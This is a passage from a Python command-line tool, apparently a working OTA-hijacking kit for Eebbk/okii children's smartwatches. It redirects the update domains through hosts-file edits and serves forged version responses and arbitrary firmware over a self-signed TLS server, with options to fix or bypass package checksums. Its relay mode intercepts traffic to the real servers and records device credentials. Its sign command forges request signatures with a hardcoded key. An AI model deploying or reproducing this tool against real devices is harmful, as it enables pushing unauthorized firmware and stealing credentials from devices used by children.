        raw3.sendall(f"GET {u.path} HTTP/1.1\r\nHost: 127.0.0.1\r\nRange: bytes=0-99\r\nConnection: close\r\n\r\n".encode())
        resp3 = _read_http_message(raw3.makefile("rb"))
        raw3.close()
        h3, _, body3 = resp3.partition(b"\r\n\r\n")
        check("Range 206 + 100B", b"206" in h3[:20] and body3 == pkg[:100], f"{len(body3)}B")

        print("== 6. 凭据抽取 ==")
        sample = (b"POST /smartwatch/version/v2/4GWatch HTTP/1.1\r\nHost: watch.okii.com\r\n"
                  b"Eebbk-Key-Id: k1\r\nEebbk-Sign: abc\r\n"
                  b"Base-Request-Param: e30=\r\nContent-Encoding: gzip\r\nContent-Length: 2\r\n\r\n{}")
        cred = extract_credentials(sample)
        check("抽取 Eebbk 头", cred.get("eebbk-key-id") == "k1" and cred.get("eebbk-sign") == "abc")
    finally:
        hsrv.shutdown(); isrv.shutdown()
        hsrv.server_close(); isrv.server_close()
        try:
            import shutil
            shutil.rmtree(tmp, ignore_errors=True)
        except Exception:
            pass

    print("\nSELFTEST: " + ("ALL PASS" if ok_all else "FAILED"))
    return 0 if ok_all else 1


# ---------------------------------------------------------------- CLI
def cmd_serve(args):
    if not args.pkg and not args.res_pack:
        log("serve 需要 --pkg <ota> 或 --res-pack <kp01>")
        return 2

    pkg_bytes = b""
    cert_path = Path(args.cert) if args.cert else None
    key_path = Path(args.key) if args.key else None
    if args.res_pack:
        data = Path(args.res_pack).read_bytes()
        ver, items = kp01.unpack(data)
        d = dict(items)
        log(f"已解开 KP01 资源包 (ver={ver}): {[k for k, _ in items]}")
        if not cert_path and "CERT" in d:
            p = LOG_DIR / "pack_cert.crt"; p.write_bytes(d["CERT"]); cert_path = p
        if not key_path and "KEYD" in d:
            p = LOG_DIR / "pack_key.key"; p.write_bytes(d["KEYD"]); key_path = p
        if not args.pkg and "RPKD" in d:
            pkg_bytes = d["RPKD"]
            log(f"使用资源包内 RPKD 作为 OTA 包 ({len(pkg_bytes):,} B)")

    if args.pkg:
        pkg_bytes = Path(args.pkg).read_bytes()
        log(f"已加载 OTA 包: {args.pkg} ({len(pkg_bytes):,} B)")

    rep = ota_pkg.verify_bytes(pkg_bytes)
    if not rep["ok"]:
        log("OTA 包三重校验不通过: " + "; ".join(rep["issues"]))
        if args.fix_checksum:
            fixed = ota_pkg.fix_bytes(pkg_bytes)
            out = Path(str(args.pkg) + ".fixed") if args.pkg else LOG_DIR / "pkg_fixed.ota"
            out.write_bytes(fixed)
            pkg_bytes = fixed
            log(f"已修复校验 -> {out} ({len(pkg_bytes):,} B)")
        elif not args.allow_invalid:
            log("拒绝下发: 加 --fix-checksum 自动修复, 或 --allow-invalid 强制(设备可能拒装)")
            return 3
    else:
        log("OTA 包三重校验通过 (XOR/SUM/CRC32)")

    if not _is_admin():
        log("[!] 当前非管理员: 写 hosts / 绑定 80、443 可能失败 (Windows 请以管理员运行)")

    # 证书
    if cert_path and key_path and cert_path.exists() and key_path.exists():
        crt, key = cert_path, key_path
        log(f"使用现有证书: {crt}")
    else:
        crt, key = make_self_signed(LOG_DIR, args.cert_cn or DEFAULT_CN, force=args.new_cert)

    ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ssl_ctx.load_cert_chain(str(crt), str(key))

    server_ip = args.hotspot_ip
    state = PushState(pkg_bytes, args.version, args.buildtime, server_ip,
                      args.http_port, args.https_port, args.serve_path,
                      args.file_scheme, args.public_url,
                      fixed_version=(args.version != "auto"))

    if not args.no_hosts:
        apply_hosts(server_ip, OTA_DOMAINS, args.hosts_file)
        atexit.register(lambda: clear_hosts(OTA_DOMAINS, args.hosts_file))

    # HTTP
    if not can_bind("0.0.0.0", args.http_port):
        if args.fix_port:
            fix_port(args.http_port)
        if not can_bind("0.0.0.0", args.http_port):
            log("HTTP 端口不可用, 退出")
            return 4
    hsrv = _DummyHTTPServer(("0.0.0.0", args.http_port), PushHandler)
    hsrv.state = state
    threading.Thread(target=hsrv.serve_forever, daemon=True).start()
    log(f"HTTP 监听 0.0.0.0:{args.http_port}")

    # HTTPS
    if not args.no_https:
        if not can_bind(server_ip, args.https_port):
            if args.fix_port:
                fix_port(args.https_port)
            if not can_bind(server_ip, args.https_port):
                if can_bind("0.0.0.0", args.https_port):
                    server_ip_https = "0.0.0.0"
                else:
                    log("HTTPS 端口不可用, 跳过 443 (可 --no-https 或 --fix-port)")
                    server_ip_https = None
            else:
                server_ip_https = server_ip
        else:
            server_ip_https = server_ip
        if server_ip_https:
            isrv = InterceptServer((server_ip_https, args.https_port), ssl_ctx, state,
                                   relay_mode=False)
            threading.Thread(target=isrv.serve_forever, daemon=True).start()
            log(f"HTTPS 监听 {server_ip_https}:{args.https_port} (TLS, 本地接管)")

    print("-" * 68)
    print("  模式: 劫持下发")
    print(f"  设备访问: {server_ip}  版本接口 -> 伪造 v{state.resolve_version()}")
    print(f"  OTA 下载: {state.download_url()}  ({len(pkg_bytes):,} B)")
    print("  手表连热点 -> 设置/关于 -> 检查更新")
    print("  Ctrl+C 停止 (自动清理 hosts)")
    print("-" * 68)
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    return 0


def resolve_upstream(domains, override):
    m = {}
    for d in domains:
        if override:
            host, _, port = override.rpartition(":")
            try:
                m[d] = (host or override, int(port) if port.isdigit() else 443)
            except ValueError:
                m[d] = (override, 443)
        else:
            try:
                m[d] = (socket.gethostbyname(d), 443)
            except Exception:
                pass
    return m


def cmd_relay(args):
    if not _is_admin():
        log("[!] 当前非管理员: 写 hosts / 绑定 80、443 可能失败")
    upstream_map = resolve_upstream(OTA_DOMAINS, args.upstream)
    log(f"relay 上游已解析: {len(upstream_map)} 个域名")
    for d, a in list(upstream_map.items())[:3]:
        log(f"  {d} -> {a[0]}:{a[1]}")

    if not args.no_hosts:
        apply_hosts(args.hotspot_ip, OTA_DOMAINS, args.hosts_file)
        atexit.register(lambda: clear_hosts(OTA_DOMAINS, args.hosts_file))

    state = PushState(b"", "auto", "", args.hotspot_ip, args.http_port,
                      args.https_port, DEFAULT_SERVE_PATH)

    # 80 HTTP relay
    PlainRelayHandler.upstream_map = upstream_map
    PlainRelayHandler.upstream_port = args.upstream_http_port
    hsrv = _DummyHTTPServer(("0.0.0.0", args.http_port), PlainRelayHandler)
    threading.Thread(target=hsrv.serve_forever, daemon=True).start()
    log(f"HTTP 监听 0.0.0.0:{args.http_port} (relay 抓包)")

    if not args.no_https:
        if not can_bind(args.hotspot_ip, args.https_port):
            if args.fix_port:
                fix_port(args.https_port)
            if not can_bind(args.hotspot_ip, args.https_port):
                log("HTTPS 端口不可用, 跳过 443")
                https_ok = False
            else:
                https_ok = True
        else:
            https_ok = True
        if https_ok:
            crt, key = make_self_signed(LOG_DIR, args.cert_cn or DEFAULT_CN)
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ctx.load_cert_chain(str(crt), str(key))
            isrv = InterceptServer((args.hotspot_ip, args.https_port), ctx, state,
                                   relay_mode=True, upstream_map=upstream_map,
                                   passthrough=args.passthrough)
            threading.Thread(target=isrv.serve_forever, daemon=True).start()
            log(f"HTTPS 监听 {args.hotspot_ip}:{args.https_port} (relay "
                f"{'passthrough' if args.passthrough else 'MITM'})")

    print("-" * 68)
    print("  模式: MITM 抓包 -> 真实上游 (抓 Eebbk-Key-Id / Eebbk-Sign / Base-Request-Param)")
    print(f"  抓包文件: {LOG_DIR / 'relay_capture.log'}")
    print(f"  凭据文件: {LOG_DIR / 'captured_creds.jsonl'}")
    print("  手表连热点 -> 检查更新")
    print("  Ctrl+C 停止 (自动清理 hosts)")
    print("-" * 68)
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    return 0


def cmd_sign(args):
    if args.body_file:
        body = Path(args.body_file).read_bytes()
    else:
        body = (args.body or "").encode()
    if args.gzip:
        body = gzip.compress(body)
    sig = eebbk_sign(args.host, args.path, body, args.key, args.port)
    print(sig)
    return 0


def main():
    ap = argparse.ArgumentParser(description="EasyMo OTA 劫持推送套件 (hosts 劫持 + 展锐 OTA 协议)")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("serve", help="劫持版本接口并下发自己的 OTA 包")
    p.add_argument("--pkg", default="", help="要下发的 OTA 包 (.ota)")
    p.add_argument("--res-pack", default="", help="KP01 资源包(可选, 内含 CERT/KEYD/RPKD)")
    p.add_argument("--version", default="auto", help="伪造版本号; auto=按设备上报版本+1")
    p.add_argument("--buildtime", default="", help="伪造 buildTime (默认当前时间戳)")
    p.add_argument("--hotspot-ip", default="192.168.137.1")
    p.add_argument("--http-port", type=int, default=80)
    p.add_argument("--https-port", type=int, default=443)
    p.add_argument("--no-https", action="store_true")
    p.add_argument("--no-hosts", action="store_true")
    p.add_argument("--hosts-file", default="", help="自定义 hosts 路径(测试用)")
    p.add_argument("--cert", default="", help="已有证书路径")
    p.add_argument("--key", default="", help="已有私钥路径")
    p.add_argument("--cert-cn", default="", help=f"自签证书 CN (默认 {DEFAULT_CN})")
    p.add_argument("--new-cert", action="store_true", help="强制重新生成证书")
    p.add_argument("--serve-path", default=DEFAULT_SERVE_PATH, help="包下发路径")
    p.add_argument("--file-scheme", choices=["http", "https"], default="http")
    p.add_argument("--public-url", default="", help="直接指定 filePath URL")
    p.add_argument("--fix-checksum", action="store_true", help="包校验不过时自动重算三重校验")
    p.add_argument("--allow-invalid", action="store_true", help="强制下发校验不过的包")
    p.add_argument("--fix-port", action="store_true", help="[破坏性] 释放被占用端口")
    p.set_defaults(func=cmd_serve)

    p = sub.add_parser("relay", help="MITM 抓包转发真实上游(抓凭据)")
    p.add_argument("--hotspot-ip", default="192.168.137.1")
    p.add_argument("--http-port", type=int, default=80)
    p.add_argument("--https-port", type=int, default=443)
    p.add_argument("--no-https", action="store_true")
    p.add_argument("--no-hosts", action="store_true")
    p.add_argument("--hosts-file", default="")
    p.add_argument("--relay-passthrough", "--passthrough", dest="passthrough", action="store_true")
    p.add_argument("--upstream", default="", help="HTTPS 上游 host:port")
    p.add_argument("--upstream-http-port", type=int, default=80)
    p.add_argument("--cert-cn", default="")
    p.add_argument("--fix-port", action="store_true")
    p.set_defaults(func=cmd_relay)

    p = sub.add_parser("sign", help="计算 Eebbk-Sign")
    p.add_argument("--host", default="watch.okii.com")
    p.add_argument("--port", type=int, default=443)
    p.add_argument("--path", default="/smartwatch/version/v2/4GWatch")
    p.add_argument("--body", default="")
    p.add_argument("--body-file", default="")
    p.add_argument("--key", default="EebbkKf1Watch")
    p.add_argument("--gzip", action="store_true", help="先 gzip 压缩 body 再签名")
    p.set_defaults(func=cmd_sign)

    p = sub.add_parser("selftest", help="离线端到端自测")
    p.set_defaults(func=lambda a: selftest())

    args = ap.parse_args()
    return args.func(args)


if __name__ == "__main__":
    raise SystemExit(main())
